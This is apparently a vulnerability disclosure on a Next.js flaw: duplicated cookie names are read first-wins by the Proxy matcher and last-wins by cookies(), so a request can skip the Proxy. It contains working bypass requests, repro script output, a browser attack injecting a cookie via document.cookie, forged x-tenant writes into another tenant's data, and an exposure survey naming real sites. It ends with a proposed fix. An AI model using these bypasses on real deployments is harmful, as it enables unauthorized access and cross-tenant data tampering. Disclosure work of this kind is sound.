# A duplicated cookie skipped the Proxy matcher in Next.js

For a duplicated cookie name, the Proxy matcher reads the first copy and `cookies()` reads the last. A request with `Cookie: auth=0; auth=1` skips the Proxy and still renders the protected content.

## The bug

Next.js parses a duplicated cookie name twice with opposite rules. One request can fail the condition that runs the Proxy and still render the value the Proxy protects.

A Proxy matcher can require a cookie value:

```ts
export const config = {
  matcher: [{ source: "/guarded/:path*", has: [{ type: "cookie", key: "auth", value: "1" }] }],
};
```

`matchHas` (`shared/lib/router/utils/prepare-destination.ts`) evaluates the condition. It parses cookies through `getCookieParser`, which calls `compiled/cookie`. That parser keeps the **first** occurrence of a name (`if (undefined == t[v])`).

The page reads the same cookie through `cookies()`. `cookies()` builds a `RequestCookies` from the headers and calls `map.set(name, value)`, so it keeps the **last** occurrence.

One header gives two answers:

```text
Cookie: auth=0; auth=1   matcher sees "0"  -> condition fails, Proxy does not run
                         page sees    "1"  -> renders the protected content
```

A deployed app on `next@16.6.0-canary.20` reproduces this with both `next start` and Vercel:

```text
Cookie: auth=1          -> 200  x-proxy=ran    secret=SECRET-VISIBLE
Cookie: auth=0; auth=1  -> 200  x-proxy=<gone> secret=SECRET-VISIBLE
Cookie: auth=1; auth=0  -> 200  x-proxy=ran    secret=DENIED
```

The missing `x-proxy` header shows that the Proxy did not run. `SECRET-VISIBLE` is the value `cookies()` returned.

A browser produces the duplicate whenever another host under the same registrable domain sets `Domain=.example.com; Path=/`. RFC 6265 orders the longest path first. Any client that is not a browser can send both copies.

The same file already fixed this for repeated query keys with `repeatedValues: 'every-value'`. It gives the reason: "so that a duplicate can't skip the Proxy for a handler that reads a different value". The cookie branch kept the path that reads a single value, and the native Go proxy already refuses the request outright: it compiles a repeat check from `getCookieConditionDuplicatePattern` and throws `InvalidGoProxyRequestError` when a condition's cookie appears twice (`dist/server/lib/native-proxy-matcher.js:47`, `:88`). The JavaScript matcher (`dist/shared/lib/router/utils/prepare-destination.js:69`) has no such check.

## What a skipped Proxy is worth

A matcher decides whether to run the Proxy, and the page decides what to show, but both count cookies by name. Two copies of one name make those decisions disagree, and no Proxy code has to trust anything for that to matter:

```tsx
// app/gated/page.tsx
const jar = await cookies();
return <main>role.[{jar.get("role")?.value ?? "none"}].</main>;
```

```ts
export const config = {
  matcher: [{ source: "/gated", has: [{ type: "cookie", key: "role", value: "admin" }] }],
};
```

On `next@16.5.2` and on `next@16.6.0-canary.21`, under `next start`, `audit/repro/tenant-escalation.sh` prints:

```console
# a page that reads its own cookie, no Proxy code involved
Cookie: role=admin                 gate: ran     -> role.[admin]
Cookie: role=evil; role=admin      gate: skipped -> role.[admin]
Cookie: role=admin; role=evil      gate: ran     -> role.[evil]
```

Row two is a client that only ever held `role=evil` rendering the admin view: the matcher read `evil` and skipped the gate, then `cookies()` read `admin`. Row three is the inverse, and it needs no skipped gate at all: the matcher read `admin` and ran, and the page rendered `evil`. Either order is one a browser produces when a cookie on a longer path shares the name with one on a shorter path, because RFC 6265 sends the longer path first.

The second order also crosses the security boundary rather than only the display one, since the Proxy is where a request's identity gets written down:

```ts
export function proxy(request: NextRequest) {
  const headers = new Headers(request.headers);
  headers.set("x-tenant", request.cookies.get("tenant")?.value ?? "unset");
  return NextResponse.next({ request: { headers } });
}
export const config = {
  matcher: [
    { source: "/tenant", has: [{ type: "cookie", key: "tenant", value: "acme" }] },
    { source: "/api/orders", has: [{ type: "cookie", key: "tenant", value: "acme" }] },
  ],
};
```

```console
Cookie: tenant=acme                x-tenant: victim  -> <main>tenant.[acme].</main>
Cookie: tenant=evil; tenant=acme   x-tenant: victim  -> <main>tenant.[victim].</main>
Cookie: tenant=acme; tenant=evil   x-tenant: victim  -> <main>tenant.[evil].</main>
Cookie: tenant=evil; tenant=acme   x-tenant: <none>  -> <main>tenant.[headers-from-client].</main>
# the tenant data is another process: pid is the ops service, appPid is Next
{"service":"ops-service","pid":1366587,"tenant":"acme","list":[],"appPid":1366970}
# gate skipped, so the client's own x-tenant reaches the other process
{"service":"ops-service","pid":1366587,"tenant":"victim","list":["forged-for-victim"],"appPid":1366970}
# gate ran, and the Proxy injected the last copy of the cookie
{"service":"ops-service","pid":1366587,"tenant":"evil","list":[],"appPid":1366970}
# the victim's own read returns the row it never wrote
{"service":"ops-service","pid":1366587,"tenant":"victim","list":["forged-for-victim"],"appPid":1366970}
# the data service refuses a direct caller: it has its own gate
{"error":"direct caller","needs":"x-internal-key"}
# past that gate, the identity is the header and nothing else
{"service":"ops-service","pid":1366587,"tenant":"victim","list":["forged-for-victim"]}
```

Row two is the order a browser sends whenever a cookie on `Path=/tenant` shares the name with one on `Path=/`: the matcher sees `evil`, the Proxy never runs, and the client's own `x-tenant: victim` is believed. Row three needs no skipped Proxy: the Proxy validates `acme` and then `request.cookies.get` writes `evil` into the header, so the Proxy spends one copy and uses the other. The last two rows are the write: the attacker never held a `victim` session, the victim's next read returns the attacker's order, and both requests answer `200` without a log line.

## The two components

The rows above carry two process ids because the tenant data is not in the Next server. `pid` is a second process that owns the rows and believes the `x-tenant` header it is handed; `appPid` is the Next server that forwards it. The second-to-last row asks that process directly and is refused: it has its own gate, a shared key only the app holds, so the boundary is enforced rather than assumed. The last row passes that gate with a key and no cookie, and the service serves `victim`'s rows because `x-tenant` is the only identity it has. That is the ordinary shape of a self-hosted deployment — an edge that decides identity in front of a service that owns data — and it is what makes this a scope change rather than a routing bug: the component that guessed wrong (the matcher, in `appPid`) is not the component that lost the data (the service, in `pid`), and the second one holds a key that proves the request came from the app but says nothing about who the app was serving.

Scored as one authority, a duplicate cookie is `AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:N` = **9.1**. Scored across the boundary the transcript shows — matcher in one process, data in another — the same bytes are `AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:N` = **10.0**. The evidence is identical; only the question changes.

`10.0` is the ceiling of that reading, not what every deployment earns. It needs `PR:N`, which holds while the gated cookie is a value the client chooses, as both lab matchers are. Where the gate checks a signed session the attacker must already hold, `PR` is `L`: the same split is **9.6** across the boundary and **8.1** inside one authority, and a gate that only hides content rather than data drops to **5.8**.

## Where it lands in production

`audit/repro/cookie-live-exposure.mjs` asks three questions of 24 live sites, all answerable from outside: is it Next, does a route answer `3xx` to a client with no session, and what shape is the cookie that gate reads.

| site           | logged-out gate  | cookies it sets, and where they are scoped                               |
| -------------- | ---------------- | ------------------------------------------------------------------------ |
| `cal.com`      | `307 /settings`  | `cal_signed_in` at `path=/`, `__Secure-cal_acquisition_v1` at `.cal.com` |
| `vercel.com`   | `307 /admin`     | `_v-consent`, `_v-visitor-id` all at `.vercel.com`                       |
| `clerk.com`    | `308 /dashboard` | `__signed_in` at `path=/`                                                |
| `hashnode.com` | `307 /settings`  | `__Host-authjs.csrf-token` at `path=/`, `__Secure-authjs.callback-url`   |
| `elastic.co`   | —                | `euid` at `.elastic.co`, sent **twice in one response**                  |

Twelve of the 24 are Next with a cookie-gated route, and one of those twelve uses a `__Host-` cookie. That is the whole exposure question, because `__Host-` is the only prefix that forbids a duplicate: it requires `Secure`, `Path=/` and no `Domain`, so a browser can hold exactly one, and the bug needs two. A plain cookie, or a `__Secure-` one, can exist at a second path or on a parent domain, and then the browser sends both. `vercel.com` puts every cookie on `Domain=.vercel.com`, so any `*.vercel.com` origin can add a copy; `cal.com` does the same with `.cal.com`.

Ordering is not a coin flip. RFC 6265 §5.4 lists cookies with longer paths first and, among equal paths, the earlier creation first, so a cookie on `Path=/tenant` precedes the one on `Path=/` — and `document.cookie = "role=x; path=/tenant"` from any script already running on the origin puts its copy in front of the gate. That is how a marketing tag or a low-severity XSS becomes an auth bypass.

That ordering is measured, not assumed. `audit/repro/browser-attack-cdp.mjs` drives a real Chromium over CDP, so the jar, the ordering and the `Cookie` header are the browser's own; the line below is captured off the wire, and the attacker's entire input is one `document.cookie` statement.

```console
$ node audit/repro/browser-attack-cdp.mjs 3211
# chromium holds the jar; the Cookie lines are captured off the wire
  document.cookie = "tenant=acme; path=/"
  Cookie: tenant=acme
  GET /api/orders -> {"service":"ops-service","pid":1366587,"tenant":"acme","list":[],"appPid":1366970}

  document.cookie = "tenant=none; path=/api"   <- one line, any script on the origin
  Cookie: tenant=none; tenant=acme   <- /api first, per RFC 6265 5.4
  GET  /api/orders -> {"service":"ops-service","pid":1366587,"tenant":"none","list":[],"appPid":1366970}
  POST /api/orders  x-tenant: victim -> {"service":"ops-service","pid":1366587,"tenant":"victim","list":["attacker-row"],"appPid":1366970}
```

The browser puts the `/api` copy first even though it was created second — length beats age — the matcher reads `none` and skips the gate, so the Proxy never writes `x-tenant` and the header the attacker adds reaches the route and the data process, which answers with the row the victim's own read then returns.

None of this shows up in an anonymous scan, which is why the bug survives: `audit/repro/gate-live-reach.mjs` tries every cookie a site sets, plus ten common names, on every `3xx` route and prints `no logged-out gate accepted a cookie`; `audit/repro/cookie-live-echo.mjs` sets a sentinel value and looks for it in the HTML and finds no echo on any of 20 sites. Logged-out content is prebuilt and every gate checks a signed session, so proving the split on a live site needs two sessions rather than two requests. The lab has two.

The other half is not in the framework. `has` decides whether the Proxy runs, so a request that fails the condition gets no Proxy at all — and any header the Proxy would have overwritten keeps the client's value. `audit/repro/anonymous-escalation.sh` sends no cookie and no duplicate, only `x-tenant: victim`, and still writes into that tenant:

```console
$ ./audit/repro/anonymous-escalation.sh 3210
-- no cookie, one header: the client names the tenant
   GET  /api/orders   x-tenant: victim               -> {"service":"ops-service","pid":1365969,"tenant":"victim","list":[],"appPid":1366440}
   POST /api/orders   x-tenant: victim               -> {"service":"ops-service","pid":1365969,"tenant":"victim","list":["anonymous-row"],"appPid":1366440}
```

So a condition-gated Proxy is not a gate: it is an identity stamp that is off for every request that misses the condition. Put the gate in `source` and let the Proxy run for every request on the path, or stamp the identity unconditionally and have the route reject what it dislikes.

## The model

The model sends two copies of one cookie name. The gate reads the first copy and the page reads the last. The page renders when it sees `"1"`. `protectedContentOnlyAfterGate` says that must happen only after the gate also saw `"1"`.

```ts
let tested = false;
let gateRan = false;
let rendered = false;

export function request(first: "0" | "1", last: "0" | "1"): void {
  if (tested) return;
  gateRan = first === "1";
  rendered = last === "1";
  tested = true;
}

export function protectedContentOnlyAfterGate(): boolean {
  return !tested || !rendered || gateRan;
}
```

## What TLA-ts found

```text
Error: Invariant protectedContentOnlyAfterGate is violated.

State 1: <Initial predicate>
/\ tested = FALSE
/\ gateRan = FALSE
/\ rendered = FALSE

State 2: <request("0","1")>
/\ tested = TRUE
/\ gateRan = FALSE
/\ rendered = TRUE
```

## The fix

The fix does not choose a copy when a name is duplicated. A repeated cookie makes the two readers untrustworthy, so the condition fails closed.

```diff
--- a/packages/next/src/shared/lib/router/utils/prepare-destination.ts
+++ b/packages/next/src/shared/lib/router/utils/prepare-destination.ts
@@ -90,7 +90,15 @@ export function matchHas(
         break
       }
       case 'cookie': {
-        if ('cookies' in req) {
+        // `cookie.parse` keeps the first occurrence of a duplicated name and
+        // `cookies()` keeps the last, so a duplicate can make this matcher and
+        // the handler disagree about the same request. Do not pick a winner.
+        const duplicates = (req.headers.cookie ?? '')
+          .split(';')
+          .filter((part) => part.trim().startsWith(`${hasItem.key}=`)).length
+        if (duplicates > 1) {
+          value = undefined
+        } else if ('cookies' in req) {
           value = req.cookies[hasItem.key]
         } else {
           const cookies = getCookieParser(req.headers)()
```
